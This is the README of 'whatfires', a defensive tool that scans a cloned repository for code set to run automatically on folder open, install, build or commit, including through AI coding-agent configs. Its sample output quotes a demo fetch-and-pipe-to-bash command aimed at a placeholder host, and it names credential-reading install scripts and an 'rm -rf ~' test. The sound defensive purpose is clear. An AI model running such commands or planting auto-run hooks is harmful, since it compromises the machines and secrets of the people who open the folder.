# whatfires

**English** · [Español](https://github.com/Capacitator/whatfires/blob/main/docs/README.es.md)

**See what a repo will run when you open it, install it or build it. Before you do.**

![whatfires output on the demo repo](https://raw.githubusercontent.com/Capacitator/whatfires/main/docs/demo.svg)

You got a "coding test" from a recruiter, or you cloned a project from a tutorial. Before you press
*Trust* in VS Code, run `npm install`, or start an AI coding agent in the folder, run:

```bash
pipx install whatfires
whatfires .
```

From a clone, without installing: `python3 /path/to/whatfires/whatfires some-folder`. Do not use `python3 -m whatfires` inside a
folder you don't trust: with `-m`, Python itself looks for modules such as `types.py` in that folder first, and runs them.

It goes through [the places it knows](https://github.com/Capacitator/whatfires/blob/main/docs/WHAT-IT-CHECKS.md) where a folder can bring code that
runs by itself, and lists what it finds, **grouped by when it fires**: when you *open* the folder, when you *install*
dependencies, when you *build/test*, when you *commit*.
It only reads files. It never runs, imports or evaluates anything from the folder.

- Python 3.10+, standard library only, no network, works offline.
- Exit code for scripts: `whatfires . --fail-on high` returns 1 if anything high is found.
- `whatfires . --format markdown` for GitHub issues and chats. Check paths and snippets before sharing.
- `--json` (or `--format json`) for tools. Text is the default.
- `--min medium` hides lower-severity entries in text and Markdown. Totals still count all findings.

## Why this exists

Opening a folder is no longer a safe act:

- **Fake job interviews.** Trend Micro's analysis of the "Void Dokkaebi" fake-interview campaign (published April 2026) counted 750+
  infected repos and 500+ malicious VS Code task files that run on folder open
  ([Trend Micro](https://www.trendmicro.com/en_us/research/26/d/void-dokkaebi-uses-fake-job-interview-lure-to-spread-malware-via-code-repositories.html)).
  The payloads were sometimes hidden inside fake font and image files.
- **AI coding tools.** Check Point Research showed that project files in a cloned repo (`.claude/settings.json` hooks,
  `.mcp.json` servers, an `ANTHROPIC_BASE_URL` override) could run commands or leak an API key when someone opened the folder
  in Claude Code (CVE-2025-59536 and CVE-2026-21852, plus a hooks advisory; see
  [their write-up](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files/)).
  These are fixed, but "the config in the repo is trusted" is a pattern every editor and agent shares.
- Plus the old classics: npm `postinstall`, `setup.py`, git hooks, devcontainers.

`whatfires` looks at *the folder you just cloned* and answers one question in plain words: **what runs, and when?**
More background and how the idea was chosen: [docs/EVIDENCE.md](https://github.com/Capacitator/whatfires/blob/main/docs/EVIDENCE.md).

## What it looks like

Output (abridged) on the harmless demo repo in [`examples/fake-interview-repo`](https://github.com/Capacitator/whatfires/tree/main/examples/fake-interview-repo)
(every URL there is `.invalid` or a documentation IP, and nothing in it is ever executed):

```text
Runs when you OPEN the folder in an editor or AI coding tool
  HIGH   VS Code task "setup-environment" runs automatically on folder open
         .vscode/tasks.json:8
         VS Code starts it once you trust the folder; versions from 2026 on ask one more time,
         until you say Allow once; downloads from the network and pipes it straight into an
         interpreter
         > curl -s https://paste.example.invalid/raw/abc123 | bash
  HIGH   project settings set ANTHROPIC_BASE_URL
  HIGH   enableAllProjectMcpServers is true
  MEDIUM Claude Code hook on SessionStart

Runs when you INSTALL dependencies (npm/pip/yarn ...)
  HIGH   npm script "postinstall" runs during npm install
         runs scripts/setup.js; scripts/setup.js: reads credential, browser or crypto-wallet locations; ...
```

It follows `node setup.js`, `npm run x` and `cd dir && node y` into files that ship in the repo, and names what it recognises there, such as a download or a read of your SSH keys.
In files that those scripts load with `require`, `import` or `source`, two steps deep, it only reports what is high.

## What it checks

VS Code tasks and settings, npm and Composer scripts, git dependencies (also in `overrides` and `resolutions`), `.npmrc`/`.yarnrc.yml`, devcontainers, build events
of .NET projects, settings and hooks of Claude Code, Cursor and Gemini CLI, MCP configs (also VS Code and Codex), AI instruction files (invisible Unicode,
hidden comments), `.envrc`, mise hooks, `setup.py`, `.pth` files, pip index overrides, pre-commit/Husky,
Cargo configs, Dockerfiles and Compose files, `.gitmodules`, fake font/image files that are really text, code hidden after long runs of spaces or in invisible characters,
and active hooks or exec options inside a copied `.git` folder.
Full list with severities: [docs/WHAT-IT-CHECKS.md](https://github.com/Capacitator/whatfires/blob/main/docs/WHAT-IT-CHECKS.md).

## How noisy is it?

Version 0.4.0 on the newest commit of 764 open source repos, 2 Jan 2027. The first 474 are popular ones that I picked by hand and used to fix the rules, so that column
is friendlier than it should be. The others came later:

| highest finding | 474 popular, used for tuning | 90 other popular | 100 popular, picked by search | 100 small (20 to 300 stars) |
|---|---|---|---|---|
| **high** | 20 (4%) | 2 (2%) | 3 | 2 |
| **medium** | 140 (30%) | 37 (41%) | 18 | 24 |
| info or nothing | 314 (66%) | 51 (57%) | 79 | 74 |

Of the 37 high findings, one is a wrong statement: a test checks that `rm -rf ~` is refused, and whatfires takes it for a command. Two more in the last columns were wrong
in a first run and are fixed. The others are right, and harmless: containers with full privileges, devcontainers that download and run an installer, tests that start encoded PowerShell.
Medium means worth a look: a Dockerfile with `curl ... | sh`, git dependencies, Claude Code hooks, MCP servers, risky workflows. A scan took 0.19 seconds in the middle, 6.5 at most.
[docs/NOISE-SAMPLE.md](https://github.com/Capacitator/whatfires/blob/main/docs/NOISE-SAMPLE.md) has the list and the method. From a clone of this repo, `python3 tools/sample_run.py <your clones>` measures it on your own.

It says nothing about how much real malware it catches: I did not download any. The tests use synthetic files
built from the *techniques* in public reports, plus hostile-input tests (huge files, symlinks, escape codes, bad JSON).
If you have a safe sample or a report with file contents, an issue or PR is very welcome.

## Does this already exist?

Partly. [preflight](https://github.com/howardhsieh/preflight) is the closest and a bit older. It also follows a command into the scripts it starts and publishes
its own false alarm numbers, and it knows places that whatfires does not: JetBrains, Zed, Gradle and Maven wrappers, Nix. Try both.
[repo-trust-scan](https://github.com/Uky0Yang/repo-trust-scan) and [clone-guard](https://github.com/SaqibInTech/vscode-clone-guard) also check a repo before you open it.
[GuardDog](https://github.com/DataDog/guarddog) looks for malware in packages, and can also scan a folder.

What whatfires has: a list ordered by when something runs, checks for a poisoned `.git/config`, `.npmrc` and `pull_request_target` workflows, and
[a list of what it does not see](https://github.com/Capacitator/whatfires/blob/main/docs/WHAT-IT-CHECKS.md#not-covered-yet).

## Limits (please read)

- This is a **checklist, not antivirus**. A clean result does not make code safe; it means nothing in the known
  auto-run places looked wrong. Obfuscated JavaScript inside ordinary source files is mostly out of scope.
- A `curl ... | sh` inside a normal install script is common, so scripts you must run by hand are only reported
  when they look like hiding or stealing, not just downloading.
- Ordinary `build`, `test` and `make` commands are not listed, only risky ones. Folders such as `node_modules`, `vendor` and `dist` are skipped, unless an auto-run command starts a file in one.
- It does not look at lockfiles, Ruby, Xcode, JetBrains, Vim, Emacs, Nix, `just` or lefthook files, Gradle or Maven. In Dockerfiles it looks for downloads that are run at once and for `ADD` from a URL, in Compose files only for `privileged: true`.
- Unknown code belongs in a VM or container, whatever this tool says.

## Use it before you trust a folder

```bash
git clone https://example.com/some/repo.git
whatfires repo
```

Cloning alone does not run the repo's code. Read the report first, and only then open the folder in an editor.

As a pre-flight in CI for your own repo: `whatfires . --fail-on high` (about a third of the repos above have a medium, so start with high).

To silence findings you already know about, list them in a `.whatfires-ignore` file at the top of the repo, one `rule:path` per line,
and add `--use-ignore-file`:

```text
# our own setup script, reviewed
npm-lifecycle:package.json
```

`--json` shows the rule and path of each finding. An entry covers every finding of that rule in that file, also new ones, so keep the list short.
The report always says how many findings were ignored, and which entries match nothing. Without the flag the file is not used,
because a repo you don't trust could ship one to hide things.
The same goes for CI on pull requests from strangers: the pull request can edit the ignore file, so review changes to it.

## Develop

```bash
python3 -m unittest discover -s tests -v
python3 tools/render_svg.py examples/fake-interview-repo docs/demo.svg   # regenerate the picture
```

See [CONTRIBUTING.md](https://github.com/Capacitator/whatfires/blob/main/CONTRIBUTING.md). New detectors are the best contribution, and the
[good first issues](https://github.com/Capacitator/whatfires/issues?q=is%3Aissue+is%3Aopen+label%3A%22good+first+issue%22) are a good place to start.

MIT licensed.
